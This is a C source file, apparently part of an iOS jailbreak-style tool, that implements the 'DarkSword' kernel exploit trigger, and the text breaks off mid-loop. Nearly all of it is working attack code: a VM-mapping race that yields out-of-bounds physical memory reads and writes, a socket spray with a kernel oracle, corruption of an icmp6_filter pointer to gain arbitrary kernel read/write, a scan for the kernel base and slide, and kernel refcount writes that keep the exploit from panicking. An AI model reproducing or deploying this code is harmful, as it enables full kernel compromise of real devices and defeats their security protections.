//
//  ds_race.c — the DarkSword kernel exploit trigger.
//
//  Ported from github.com/opa334/darksword-kexploit (src/main.m) and the original
//  leaked chain (github.com/htimesnine/DarkSword-RCE, stage pe_main.js), which this
//  fork previously vendored as ClearSword (TheRealClarity/ClearSword, MIT). The race
//  mechanics are unchanged; what this port carries over from the fork's on-device
//  rounds 34–37 (each documented against a real panic/log):
//
//   * every spin loop is bounded and abortable (the upstream `while (1);` on a socket
//     error hung the app until the watchdog killed it),
//   * a spray budget instead of resource exhaustion,
//   * __proc_info / IOSurfacePrefetchPages resolved via dlsym (SDK stubs may not
//     export them — a link-time reference failed the whole app build, round 34),
//   * the icmp6_filter corruption is verified by reading it back before proceeding,
//   * the socket refcount bump (krw_sockets_leak_forever) is preserved verbatim — it
//     is the ONLY thing preventing a zone_require panic at process exit (round 37).
//

#include "ds_race.h"
#include "ds_krw.h"

#include <CoreFoundation/CoreFoundation.h>
#include <IOSurface/IOSurfaceRef.h>
#include <dlfcn.h>
#include <dispatch/dispatch.h>
#include <errno.h>
#include <fcntl.h>
#include <mach-o/dyld.h>
#include <mach/vm_page_size.h>
#include <netinet/icmp6.h>
#include <netinet/in.h>
#include <stdlib.h>
#include <string.h>
#include <sys/fileport.h>
#include <sys/socket.h>
#include <unistd.h>

// bsd/sys/proc_info.h: PROC_INFO_CALL_PIDFILEPORTINFO = 6,
// PROC_PIDFILEPORTSOCKETINFO = 3 (matches opa334 main.m: syscall(336, 6, getpid(), 3, ...)).
#define DS_PROC_INFO_CALL_PIDFILEPORTINFO 6
#define DS_PROC_PIDFILEPORTSOCKETINFO     3

ds_engine_offsets g_engine_offsets;
static ds_race_shared_t g_shared;
static pthread_t g_free_thread;
static bool g_free_thread_started;

#define DS_TARGET_FILE_SIZE   0x8000   // 2 pages
#define DS_MAX_OPEN_FDS       10240
#define DS_MAX_SOCKETS        0x5800
#define DS_MAX_LOCKED_SURFACES 8
#define DS_OOB_OFFSET         0x100
#define DS_OOB_SIZE           0xf00
#define DS_OOB_PAGES          2
#define DS_SPRAY_ROUND_BUDGET 64
#define DS_CORRUPT_MAX_ATTEMPTS 64
#define DS_PHYS_READ_MAX_RETRIES 32

typedef struct ds_surface_entry {
    mach_vm_address_t address;
    mach_port_t object;
    mach_vm_address_t mapping;   // the VM_FLAGS_FIXED mapping of the same object
    mach_vm_size_t size;         // mapping size — the remap after every race try
    IOSurfaceRef surface;        // NULL when surface wiring failed (dlsym unavailable)
} ds_surface_entry;

static struct {
    char executable_name[256];
    uint8_t *default_file_content;

    int read_fd;
    int write_fd;

    uint64_t random_marker;
    uint64_t wired_page_marker;

    ds_surface_entry pc;         // physically contiguous (PurpleGfxMem) mapping
    struct iovec iov;

    mach_port_t socket_ports[DS_MAX_SOCKETS];
    uint64_t socket_pcb_ids[DS_MAX_SOCKETS];
    size_t socket_count;

    ds_surface_entry locked[DS_MAX_LOCKED_SURFACES];
    size_t locked_count;

    uint64_t control_socket_pcb;
    uint64_t rw_socket_pcb;

    uint64_t highest_success_idx;
    uint64_t success_read_count;
} g_race;

uint64_t ds_race_control_socket_pcb(void) {
    return g_race.control_socket_pcb;
}

// ── IOSurface + __proc_info runtime resolution (round 34) ───────────────

static void (*ds_prefetch_pages)(IOSurfaceRef) = NULL;
static int (*ds_proc_info)(int, int, int, uint64_t, void *, int) = NULL;

static CFNumberRef ds_cfnum(uint64_t value) {
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &value);  // intentionally leaked
}

static void ds_resolve_private_symbols(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        ds_prefetch_pages = (void (*)(IOSurfaceRef))dlsym(RTLD_DEFAULT, "IOSurfacePrefetchPages");
        if (!ds_prefetch_pages) {
            DS_LOG_ERR("IOSurfacePrefetchPages unavailable — surface pages cannot be wired");
        }
        ds_proc_info = (int (*)(int, int, int, uint64_t, void *, int))dlsym(RTLD_DEFAULT, "__proc_info");
        if (!ds_proc_info) {
            DS_LOG_ERR("__proc_info unavailable — the socket gencnt oracle cannot work");
        }
    });
}

// ── Target files (the race's copy source/destination) ───────────────────

static void ds_create_target_file(const char *path) {
    FILE *fp = fopen(path, "wb");
    if (fp) {
        fwrite(g_race.default_file_content, 1, DS_TARGET_FILE_SIZE, fp);
        fclose(fp);
    }
}

static int ds_init_target_files(void) {
    char read_path[PATH_MAX] = {0}, write_path[PATH_MAX] = {0};
    confstr(_CS_DARWIN_USER_TEMP_DIR, read_path, sizeof(read_path));
    confstr(_CS_DARWIN_USER_TEMP_DIR, write_path, sizeof(write_path));
    snprintf(read_path + strlen(read_path), sizeof(read_path) - strlen(read_path), "/%08x", arc4random());
    snprintf(write_path + strlen(write_path), sizeof(write_path) - strlen(write_path), "/%08x", arc4random());

    ds_create_target_file(read_path);
    ds_create_target_file(write_path);

    g_race.read_fd = open(read_path, O_RDWR);
    g_race.write_fd = open(write_path, O_RDWR);
    remove(read_path);
    remove(write_path);

    fcntl(g_race.read_fd, F_NOCACHE, 1);
    fcntl(g_race.write_fd, F_NOCACHE, 1);

    DS_LOG("race: read_fd=%d write_fd=%d", g_race.read_fd, g_race.write_fd);
    return (g_race.read_fd >= 0 && g_race.write_fd >= 0) ? 0 : -1;
}

// ── The free thread (racing mach_vm_map(OVERWRITE)) ─────────────────────

static void *ds_free_thread_worker(void *arg) {
    ds_race_shared_t *shared = (ds_race_shared_t *)arg;

    while (atomic_load_explicit(&shared->free_thread_start, memory_order_seq_cst) == 0) {
        if (atomic_load_explicit(&shared->abort_race, memory_order_seq_cst)) { return NULL; }
    }
    mach_vm_address_t target = atomic_load_explicit(&shared->free_target_sync, memory_order_seq_cst);
    mach_vm_size_t size = atomic_load_explicit(&shared->free_target_size_sync, memory_order_seq_cst);
    while (atomic_load_explicit(&shared->go_sync, memory_order_seq_cst) == 0) {
        if (atomic_load_explicit(&shared->abort_race, memory_order_seq_cst)) { return NULL; }
    }

    while (atomic_load_explicit(&shared->go_sync, memory_order_seq_cst) != 0) {
        while (atomic_load_explicit(&shared->race_sync, memory_order_seq_cst) == 0) {
            if (atomic_load_explicit(&shared->abort_race, memory_order_seq_cst)) { return NULL; }
        }
        mach_port_t object = (mach_port_t)atomic_load_explicit(&shared->target_object_sync, memory_order_seq_cst);
        mach_vm_offset_t offset = atomic_load_explicit(&shared->target_object_offset_sync, memory_order_seq_cst);

        kern_return_t kr = mach_vm_map(mach_task_self(), &target, size, 0,
                                       VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
                                       object, offset, 0,
                                       VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            DS_LOG_ERR("free thread: mach_vm_map: %s (%d)", mach_error_string(kr), kr);
            ds_krw_faulted = true;
            atomic_store_explicit(&shared->abort_race, 1, memory_order_seq_cst);
            atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
            return NULL;
        }
        atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
    }
    return NULL;
}

static void ds_abort_race(void) {
    atomic_store_explicit(&g_shared.abort_race, 1, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.go_sync, 0, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.race_sync, 1, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.free_thread_start, 1, memory_order_seq_cst);
    if (g_free_thread_started) {
        pthread_join(g_free_thread, NULL);
        g_free_thread_started = false;
    }
}

// ── Physically contiguous mapping (PurpleGfxMem) + OOB read/write ───────

static int ds_create_pc_mapping(ds_surface_entry *out, mach_vm_size_t size) {
    CFMutableDictionaryRef dict = CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
                                                            &kCFTypeDictionaryKeyCallBacks,
                                                            &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(dict, CFSTR("IOSurfaceAllocSize"), ds_cfnum(size));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceMemoryRegion"), CFSTR("PurpleGfxMem"));

    IOSurfaceRef surface = IOSurfaceCreate(dict);
    CFRelease(dict);
    if (!surface) { return -1; }

    mach_vm_address_t base = (mach_vm_address_t)IOSurfaceGetBaseAddress(surface);
    mach_vm_size_t entry_size = size;
    mach_port_t memory_object = MACH_PORT_NULL;
    kern_return_t kr = mach_make_memory_entry_64(mach_task_self(), &entry_size, base,
                                                 VM_PROT_DEFAULT, &memory_object, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        CFRelease(surface);
        return -1;
    }

    mach_vm_address_t mapping = 0;
    kr = mach_vm_map(mach_task_self(), &mapping, size, 0,
                     VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR, memory_object, 0, 0,
                     VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
    CFRelease(surface);
    if (kr != KERN_SUCCESS) {
        mach_port_deallocate(mach_task_self(), memory_object);
        return -1;
    }

    out->address = base;
    out->object = memory_object;
    out->mapping = mapping;
    out->size = size;
    out->surface = NULL;
    return 0;
}

/// Create an IOSurface AT `address` and prefetch ("mlock") its pages — the second half
/// of the race primitive. `surface` is kept referenced in g_race.locked.
static int ds_surface_mlock(mach_vm_address_t address, mach_vm_size_t size) {
    if (g_race.locked_count >= DS_MAX_LOCKED_SURFACES) { return -1; }

    CFMutableDictionaryRef dict = CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
                                                            &kCFTypeDictionaryKeyCallBacks,
                                                            &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(dict, CFSTR("IOSurfaceAddress"), ds_cfnum(address));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceAllocSize"), ds_cfnum(size));

    IOSurfaceRef surface = IOSurfaceCreate(dict);
    CFRelease(dict);
    if (!surface) {
        DS_LOG_ERR("surface_mlock: IOSurfaceCreate failed at %#llx", (unsigned long long)address);
        return -1;
    }
    if (!ds_prefetch_pages) {
        CFRelease(surface);
        DS_LOG_ERR("surface_mlock: prefetch unavailable — refusing unwired pages");
        return -1;
    }
    ds_prefetch_pages(surface);

    ds_surface_entry *e = &g_race.locked[g_race.locked_count++];
    e->address = address;
    e->object = MACH_PORT_NULL;
    e->mapping = 0;
    e->surface = surface;
    return 0;
}

static void ds_surface_release_all(void) {
    for (size_t i = 0; i < g_race.locked_count; i++) {
        if (g_race.locked[i].surface) { CFRelease(g_race.locked[i].surface); }
        if (g_race.locked[i].object != MACH_PORT_NULL) {
            mach_port_deallocate(mach_task_self(), g_race.locked[i].object);
        }
    }
    g_race.locked_count = 0;
}

/// One OOB read attempt: the pwritev path believes it writes to the contiguous
/// mapping M0; the free thread swaps the mapping to M1 (not guaranteed contiguous)
/// inside the race window, so the copy's second page reads whatever physical page
/// follows — the OOB window. Returns KERN_SUCCESS when the marker changed.
static kern_return_t ds_physical_oob_read(mach_port_t memory_object, mach_vm_offset_t mo_offset,
                                          uint8_t *buffer) {
    atomic_store_explicit(&g_shared.target_object_sync, memory_object, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.target_object_offset_sync, mo_offset, memory_order_seq_cst);

    g_race.iov.iov_base = (void *)(g_race.pc.mapping + 0x3f00);
    g_race.iov.iov_len = DS_OOB_OFFSET + DS_OOB_SIZE;

    memcpy(buffer, &g_race.random_marker, sizeof(uint64_t));
    memcpy((void *)(g_race.pc.mapping + 0x3f00 + DS_OOB_OFFSET), &g_race.random_marker, sizeof(uint64_t));

    bool read_succeeded = false;
    ssize_t w = 0;
    for (uint64_t try_idx = 0; try_idx < (g_race.highest_success_idx + 100); try_idx++) {
        atomic_store_explicit(&g_shared.race_sync, 1, memory_order_seq_cst);
        w = pwritev(g_race.read_fd, &g_race.iov, 1, 0x3f00);
        while (atomic_load_explicit(&g_shared.race_sync, memory_order_seq_cst) == 1) {
            if (atomic_load_explicit(&g_shared.abort_race, memory_order_seq_cst)) { break; }
        }
        if (atomic_load_explicit(&g_shared.abort_race, memory_order_seq_cst)) { break; }

        mach_vm_address_t map_addr = g_race.pc.mapping;
        kern_return_t kr = mach_vm_map(mach_task_self(), &map_addr, g_race.pc.size,
                                       0, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, g_race.pc.object, 0, 0,
                                       VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            DS_LOG_ERR("oob_read: mach_vm_map: %s (%d)", mach_error_string(kr), kr);
            ds_krw_faulted = true;
            atomic_store_explicit(&g_shared.abort_race, 1, memory_order_seq_cst);
            break;
        }

        if (w == -1) {
            pread(g_race.read_fd, buffer, DS_OOB_SIZE, 0x3f00 + DS_OOB_OFFSET);
            uint64_t marker = 0;
            memcpy(&marker, buffer, sizeof(marker));
            if (marker != g_race.random_marker) {
                read_succeeded = true;
                g_race.success_read_count++;
                if (try_idx > g_race.highest_success_idx) { g_race.highest_success_idx = try_idx; }
                break;
            }
            usleep(1);
        }
        if (try_idx == 500) { break; }
    }
    atomic_store_explicit(&g_shared.target_object_sync, 0, memory_order_seq_cst);
    return read_succeeded ? KERN_SUCCESS : 1;
}

static kern_return_t ds_physical_oob_read_with_retry(mach_port_t memory_object,
                                                     mach_vm_offset_t mo_offset, uint8_t *buffer) {
    kern_return_t kr = 1;
    for (int attempt = 0; attempt < DS_PHYS_READ_MAX_RETRIES; attempt++) {
        kr = ds_physical_oob_read(memory_object, mo_offset, buffer);
        if (kr == KERN_SUCCESS) { return KERN_SUCCESS; }
        if (atomic_load_explicit(&g_shared.abort_race, memory_order_seq_cst)) { break; }
    }
    memset(buffer, 0, DS_OOB_SIZE);
    return kr;
}

static void ds_physical_oob_write(mach_port_t memory_object, mach_vm_offset_t mo_offset,
                                  uint8_t *buffer) {
    atomic_store_explicit(&g_shared.target_object_sync, memory_object, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.target_object_offset_sync, mo_offset, memory_order_seq_cst);

    g_race.iov.iov_base = (void *)(g_race.pc.mapping + 0x3f00);
    g_race.iov.iov_len = DS_OOB_OFFSET + DS_OOB_SIZE;
    pwrite(g_race.write_fd, buffer, DS_OOB_SIZE, 0x3f00 + DS_OOB_OFFSET);

    for (uint64_t try_idx = 0; try_idx < 20; try_idx++) {
        atomic_store_explicit(&g_shared.race_sync, 1, memory_order_seq_cst);
        preadv(g_race.write_fd, &g_race.iov, 1, 0x3f00);
        while (atomic_load_explicit(&g_shared.race_sync, memory_order_seq_cst) == 1) {
            if (atomic_load_explicit(&g_shared.abort_race, memory_order_seq_cst)) { break; }
        }
        if (atomic_load_explicit(&g_shared.abort_race, memory_order_seq_cst)) { break; }

        mach_vm_address_t map_addr = g_race.pc.mapping;
        kern_return_t kr = mach_vm_map(mach_task_self(), &map_addr, g_race.pc.size,
                                       0, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, g_race.pc.object, 0, 0,
                                       VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            DS_LOG_ERR("oob_write: mach_vm_map: %s (%d)", mach_error_string(kr), kr);
            ds_krw_faulted = true;
            atomic_store_explicit(&g_shared.abort_race, 1, memory_order_seq_cst);
            break;
        }
    }
    atomic_store_explicit(&g_shared.target_object_sync, 0, memory_order_seq_cst);
}

// ── Socket spray + PCB oracle ───────────────────────────────────────────

static uint64_t ds_spray_socket(void) {
    // The so_background_thread oracle: creating the socket on a BACKGROUND thread
    // records this thread in the socket — that is how we later walk socket → thread.
    pthread_set_qos_class_self_np(QOS_CLASS_BACKGROUND, 0);
    int fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INITIATED, 0);
    if (fd < 0) {
        DS_LOG_ERR("socket(AF_INET6, ICMPV6) failed: %s (%d)", strerror(errno), errno);
        return UINT64_MAX;
    }

    mach_port_t port = MACH_PORT_NULL;
    if (fileport_makeport(fd, &port) != 0) {
        close(fd);
        return UINT64_MAX;
    }
    close(fd);

    if (!ds_proc_info) {
        mach_port_deallocate(mach_task_self(), port);
        return UINT64_MAX;
    }

    uint8_t *info = calloc(1, 0x400);
    ds_proc_info(DS_PROC_INFO_CALL_PIDFILEPORTINFO, getpid(), DS_PROC_PIDFILEPORTSOCKETINFO,
                 port, info, 0x400);
    uint64_t inp_gencnt = 0;
    memcpy(&inp_gencnt, info + 0x110, sizeof(inp_gencnt));
    free(info);

    if (g_race.socket_count >= DS_MAX_SOCKETS) {
        mach_port_deallocate(mach_task_self(), port);
        return UINT64_MAX;
    }
    g_race.socket_ports[g_race.socket_count] = port;
    g_race.socket_pcb_ids[g_race.socket_count] = inp_gencnt;
    g_race.socket_count++;
    return port;
}

static void ds_sockets_release(void) {
    for (size_t i = 0; i < g_race.socket_count; i++) {
        mach_port_deallocate(mach_task_self(), g_race.socket_ports[i]);
    }
    g_race.socket_count = 0;
}

/// Find an inpcb of ours inside the OOB window and corrupt its icmp6_filter pointer to
/// point at the NEXT inpcb's filter — establishing the 32-byte arbitrary kernel r/w.
static int ds_find_and_corrupt(mach_port_t memory_object, mach_vm_offset_t mo_offset,
                               uint8_t *read_buffer, uint8_t *write_buffer,
                               uint64_t *seen_gencnts, size_t *seen_count) {
    uint64_t search_start = 0;
    bool target_found = false;
    uint64_t pcb_start = 0;
    void *found = NULL;
    // A pristine filter reads as 0 + two 0xff fields; the oracle scans for the
    // executable-name string (inpcb holds inp_laddr? no — the pcb holds the socket's
    // so_options? Original uses the inpcb label "executable name"). Keep original.
    const uint64_t corrupted_marker = 0x0000ffffffffffff;

    do {
        found = memmem(read_buffer + search_start, DS_OOB_SIZE - search_start,
                       g_race.executable_name, strlen(g_race.executable_name));
        if (found) {
            uint64_t found_offset = (uint64_t)((uint8_t *)found - read_buffer);
            void *filter_found = NULL;
            for (uint64_t i = found_offset; i >= 8 && !filter_found; i -= 8) {
                uint64_t word = 0;
                memcpy(&word, read_buffer + i - 8, 8);
                if (word == corrupted_marker) { filter_found = read_buffer + i - 8; }
            }
            if (filter_found) {
                uint64_t filter_offset = (uint64_t)((uint8_t *)filter_found - read_buffer);
                if (filter_offset >= g_engine_offsets.inpcb_icmp6filt + 8) {
                    pcb_start = filter_offset - (g_engine_offsets.inpcb_icmp6filt + 8);
                    target_found = true;
                    break;
                }
            }
        }
        search_start += 0x400;
    } while (found != NULL && search_start < DS_OOB_SIZE);

    if (!target_found) { return KERN_FAILURE; }

    uint64_t target_gencnt = 0;
    memcpy(&target_gencnt, read_buffer + pcb_start + 0x78, sizeof(target_gencnt));
    if (target_gencnt == g_race.socket_pcb_ids[g_race.socket_count - 1]) {
        return KERN_FAILURE;  // list head sentinel
    }

    bool ours = false;
    size_t control_idx = 0;
    for (size_t i = 0; i < g_race.socket_count; i++) {
        if (g_race.socket_pcb_ids[i] == target_gencnt) { ours = true; control_idx = i; break; }
    }
    if (!ours) { return KERN_FAILURE; }  // a freed pcb page

    for (size_t i = 0; i < *seen_count; i++) {
        if (seen_gencnts[i] == target_gencnt) { return KERN_FAILURE; }  // already tried
    }
    seen_gencnts[(*seen_count)++] = target_gencnt;

    // inpcb.inp_list.le_prev points at the previous element's le_next; new inpcbs are
    // inserted at the head, so subtracting 0x20 yields the NEXT inpcb's base.
    uint64_t next_pcb = 0;
    memcpy(&next_pcb, read_buffer + pcb_start + 0x28, sizeof(next_pcb));
    next_pcb -= 0x20;
    g_race.rw_socket_pcb = next_pcb;

    memcpy(write_buffer, read_buffer, DS_OOB_SIZE);
    *(uint64_t *)(write_buffer + pcb_start + g_engine_offsets.inpcb_icmp6filt) =
        next_pcb + g_engine_offsets.inpcb_icmp6filt;
    *(uint64_t *)(write_buffer + pcb_start + g_engine_offsets.inpcb_icmp6filt + 8) = 0;

    bool corrupted = false;
    for (int attempt = 0; attempt < DS_CORRUPT_MAX_ATTEMPTS; attempt++) {
        ds_physical_oob_write(memory_object, mo_offset, write_buffer);
        if (ds_physical_oob_read_with_retry(memory_object, mo_offset, read_buffer) != KERN_SUCCESS) {
            break;
        }
        uint64_t new_filter = 0;
        memcpy(&new_filter, read_buffer + pcb_start + g_engine_offsets.inpcb_icmp6filt, sizeof(new_filter));
        if (new_filter == next_pcb + g_engine_offsets.inpcb_icmp6filt) {
            corrupted = true;
            break;
        }
    }
    if (!corrupted) {
        DS_LOG_ERR("icmp6_filter corruption did not land after %d attempts", DS_CORRUPT_MAX_ATTEMPTS);
        return KERN_FAILURE;
    }

    // The rw socket is the NEXT port in the spray; a full spray would leave no
    // neighbour — refuse instead of reading past the array.
    if (control_idx + 1 >= g_race.socket_count) {
        DS_LOG_ERR("race: control socket is the last sprayed socket — no rw neighbour");
        return KERN_FAILURE;
    }
    int control_sock = fileport_makefd(g_race.socket_ports[control_idx]);
    uint8_t probe[32];
    socklen_t probe_len = sizeof(probe);
    memset(probe, 0, sizeof(probe));
    if (getsockopt(control_sock, IPPROTO_ICMPV6, ICMP6_FILTER, probe, &probe_len) != 0) {
        DS_LOG_ERR("probe getsockopt failed: %s (%d)", strerror(errno), errno);
        return KERN_FAILURE;
    }
    uint64_t marker = 0;
    memcpy(&marker, probe, sizeof(marker));
    // A pristine filter reads all-ones; anything else proves the corruption routed the
    // rw socket's filter at the control socket's pcb.
    if (marker == 0xffffffffffffffffULL) {
        DS_LOG_ERR("control socket corruption did not take (idx %zu)", control_idx);
        return KERN_FAILURE;
    }

    DS_LOG("race: control_socket found at idx %zu", control_idx);
    ds_krw.control_socket = control_sock;
    ds_krw.rw_socket = fileport_makefd(g_race.socket_ports[control_idx + 1]);
    return KERN_SUCCESS;
}

// ── The kernel-base search + leak_forever ───────────────────────────────

static int ds_locate_kernel_base(uint64_t *out_base, uint64_t *out_slide) {
    // control pcb -> pcbinfo -> zone -> zone name string -> kernel base scan.
    uint64_t control_pcb = 0;
    if (ds_kread64(g_race.rw_socket_pcb + 0x20, &control_pcb) != 0 || !ds_kaddr_plausible(control_pcb)) {
        DS_LOG_ERR("control_socket_pcb not a kernel pointer");
        return -1;
    }
    g_race.control_socket_pcb = control_pcb;

    uint64_t pcbinfo = 0;
    if (ds_kread64(control_pcb + 0x38, &pcbinfo) != 0 || !ds_kaddr_plausible(pcbinfo)) {
        DS_LOG_ERR("pcbinfo not a kernel pointer");
        return -1;
    }
    uint64_t ipi_zone = 0;
    if (ds_kread64(pcbinfo + 0x68, &ipi_zone) != 0 || !ds_kaddr_plausible(ipi_zone)) {
        DS_LOG_ERR("ipi_zone not a kernel pointer");
        return -1;
    }
    uint64_t zv_name = 0;
    if (ds_kread64(ipi_zone + 0x10, &zv_name) != 0 || !ds_kaddr_plausible(zv_name)) {
        DS_LOG_ERR("zone name pointer not a kernel pointer");
        return -1;
    }

    uint64_t kernel_base = zv_name & 0xFFFFFFFFFFFFC000ULL;
    const uint64_t scan_floor = kernel_base > 0x4000000ULL ? kernel_base - 0x4000000ULL : 0;
    bool found = false;
    while (kernel_base >= scan_floor && kernel_base >= DS_KERNEL_VA_MIN) {
        uint64_t head = 0;
        if (ds_kread64(kernel_base, &head) == 0 && (head & 0xFFFFFFFFULL) == 0xFEEDFACFULL) {
            uint64_t hdr = 0;
            if (ds_kread64(kernel_base + 0x8, &hdr) == 0 &&
                (hdr == 0xc00000002ULL || hdr == 0xB00000000ULL)) {
                found = true;
                break;
            }
        }
        kernel_base -= vm_page_size;
    }
    if (!found) {
        DS_LOG_ERR("kernel Mach-O header not found within 64 MiB below %#llx",
                   (unsigned long long)(zv_name & 0xFFFFFFFFFFFFC000ULL));
        return -1;
    }
    *out_base = kernel_base;
    *out_slide = kernel_base - 0xfffffff007004000ULL;
    return 0;
}

/// Bump the two r/w sockets' use counts so they are NEVER freed. On teardown the
/// corrupted icmp6_filter would otherwise be passed to kfree_type → zone_require
/// panic ("not in expected zone data.kalloc.32, found in socket") — the exact panic
/// recorded in round 36/37. Do not remove this write.
static void ds_krw_sockets_leak_forever(void) {
    uint64_t control_addr = 0, rw_addr = 0;
    if (ds_kread64(g_race.control_socket_pcb + g_engine_offsets.inpcb_inp_socket, &control_addr) != 0 ||
        ds_kread64(g_race.rw_socket_pcb + g_engine_offsets.inpcb_inp_socket, &rw_addr) != 0 ||
        !ds_kaddr_plausible(control_addr) || !ds_kaddr_plausible(rw_addr)) {
        DS_LOG_ERR("leak_forever: inp_socket did not resolve (control=%#llx rw=%#llx)",
                   (unsigned long long)control_addr, (unsigned long long)rw_addr);
        return;
    }

    uint64_t control_count = 0, rw_count = 0;
    if (ds_kread64(control_addr + g_engine_offsets.socket_so_count, &control_count) != 0 ||
        ds_kread64(rw_addr + g_engine_offsets.socket_so_count, &rw_count) != 0) {
        DS_LOG_ERR("leak_forever: so_count read failed; not writing refcounts");
        return;
    }

    ds_kwrite64(control_addr + g_engine_offsets.socket_so_count, control_count + 0x0000100100001001ULL);
    ds_kwrite64(rw_addr + g_engine_offsets.socket_so_count, rw_count + 0x0000100100001001ULL);

    uint64_t control_after = 0, rw_after = 0;
    ds_kread64(control_addr + g_engine_offsets.socket_so_count, &control_after);
    ds_kread64(rw_addr + g_engine_offsets.socket_so_count, &rw_after);
    if (control_after != control_count + 0x0000100100001001ULL ||
        rw_after != rw_count + 0x0000100100001001ULL) {
        DS_LOG_ERR("leak_forever: refcount bump did NOT land — teardown may panic");
    } else {
        DS_LOG("leak_forever: r/w sockets leaked on purpose (kept alive, cannot panic at exit)");
    }
    ds_kwrite64(g_race.rw_socket_pcb + g_engine_offsets.inpcb_icmp6filt + 8, 0);
}

// ── Entry ───────────────────────────────────────────────────────────────

int ds_race_start(const ds_branch *branch, uint64_t *out_kernel_base) {
    memset(&g_race, 0, sizeof(g_race));
    g_engine_offsets = branch->engine;
    ds_resolve_private_symbols();

    if (!ds_prefetch_pages || !ds_proc_info) {
        DS_LOG_ERR("race: required private symbols unavailable — cannot run");
        return -1;
    }

    uint32_t sz = (uint32_t)sizeof(g_race.executable_name);
    char exec_path[PATH_MAX];
    if (_NSGetExecutablePath(exec_path, &sz) == 0) {
        char *name = strrchr(exec_path, '/');
        snprintf(g_race.executable_name, sizeof(g_race.executable_name), "%s", name ? name + 1 : exec_path);
    } else {
        snprintf(g_race.executable_name, sizeof(g_race.executable_name), "AltStore");
    }

    arc4random_buf(&g_race.random_marker, sizeof(g_race.random_marker));
    g_race.default_file_content = calloc(1, DS_TARGET_FILE_SIZE);
    memset_pattern8(g_race.default_file_content, &g_race.random_marker, DS_TARGET_FILE_SIZE);

    if (ds_init_target_files() != 0) {
        DS_LOG_ERR("race: target files could not be created");
        return -1;
    }

    memset(&g_shared, 0, sizeof(g_shared));
    pthread_create(&g_free_thread, NULL, ds_free_thread_worker, &g_shared);
    g_free_thread_started = true;

    // Physically contiguous 2-page mapping: page 1 in bounds, page 2 is the one the
    // race replaces with a non-contiguous page.
    const mach_vm_size_t pc_size = DS_OOB_PAGES * vm_page_size;
    if (ds_create_pc_mapping(&g_race.pc, pc_size) != 0) {
        DS_LOG_ERR("race: PurpleGfxMem mapping unavailable");
        ds_abort_race();
        return -1;
    }
    DS_LOG("race: pc mapping %#llx", (unsigned long long)g_race.pc.mapping);
    memset_pattern8((void *)g_race.pc.mapping, &g_race.random_marker, pc_size);
    atomic_store_explicit(&g_shared.free_target_sync, g_race.pc.mapping, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.free_target_size_sync, pc_size, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.free_thread_start, 1, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.go_sync, 1, memory_order_seq_cst);

    uint8_t *read_buffer = calloc(1, DS_OOB_SIZE);
    uint8_t *write_buffer = calloc(1, DS_OOB_SIZE);
    uint64_t *seen_gencnts = calloc(DS_MAX_SOCKETS, sizeof(uint64_t));
    size_t seen_count = 0;

    const uint64_t search_mapping_size = 0x2000 * vm_page_size;   // 128 MiB
    const uint64_t total_search_pages = 0x1000 * 0x10;            // 0x40000000 (1 GiB)
    const uint64_t search_mapping_num = (total_search_pages * vm_page_size) / search_mapping_size;

    bool won = false;
    for (int round = 0; round < DS_SPRAY_ROUND_BUDGET && !won; round++) {
        // Search mappings: allocated VM_FLAGS_ANYWHERE|RANDOM_ADDR, marked per page.
        mach_vm_address_t *mappings = calloc(search_mapping_num, sizeof(mach_vm_address_t));
        size_t mappings_count = 0;
        for (uint64_t s = 0; s < search_mapping_num; s++) {
            mach_vm_address_t addr = 0;
            kern_return_t kr = mach_vm_allocate(mach_task_self(), &addr, search_mapping_size,
                                                VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
            if (kr != KERN_SUCCESS) { break; }
            for (uint64_t k = 0; k < search_mapping_size; k += vm_page_size) {
                memcpy((void *)(addr + k), &g_race.random_marker, sizeof(g_race.random_marker));
            }
            mappings[mappings_count++] = addr;
        }

        // Spray sockets with gencnt oracle.
        for (uint64_t i = 0; i < ((3 * DS_MAX_OPEN_FDS) - (4096 * 2)) && i < DS_MAX_SOCKETS; i++) {
            if (ds_spray_socket() == UINT64_MAX) { break; }
        }
        DS_LOG("race: round %d sprayed %zu sockets", round, g_race.socket_count);

        if (g_race.socket_count > 1) {
            for (size_t s = 0; s < mappings_count && !won; s++) {
                mach_vm_size_t entry_size = search_mapping_size;
                mach_port_t memory_object = MACH_PORT_NULL;
                if (mach_make_memory_entry_64(mach_task_self(), &entry_size, mappings[s],
                                              VM_PROT_DEFAULT, &memory_object, MACH_PORT_NULL) != KERN_SUCCESS) {
                    break;
                }
                if (ds_surface_mlock(mappings[s], search_mapping_size) != 0) {
                    mach_port_deallocate(mach_task_self(), memory_object);
                    break;
                }

                for (uint64_t offset = 0; offset + pc_size <= search_mapping_size; offset += vm_page_size) {
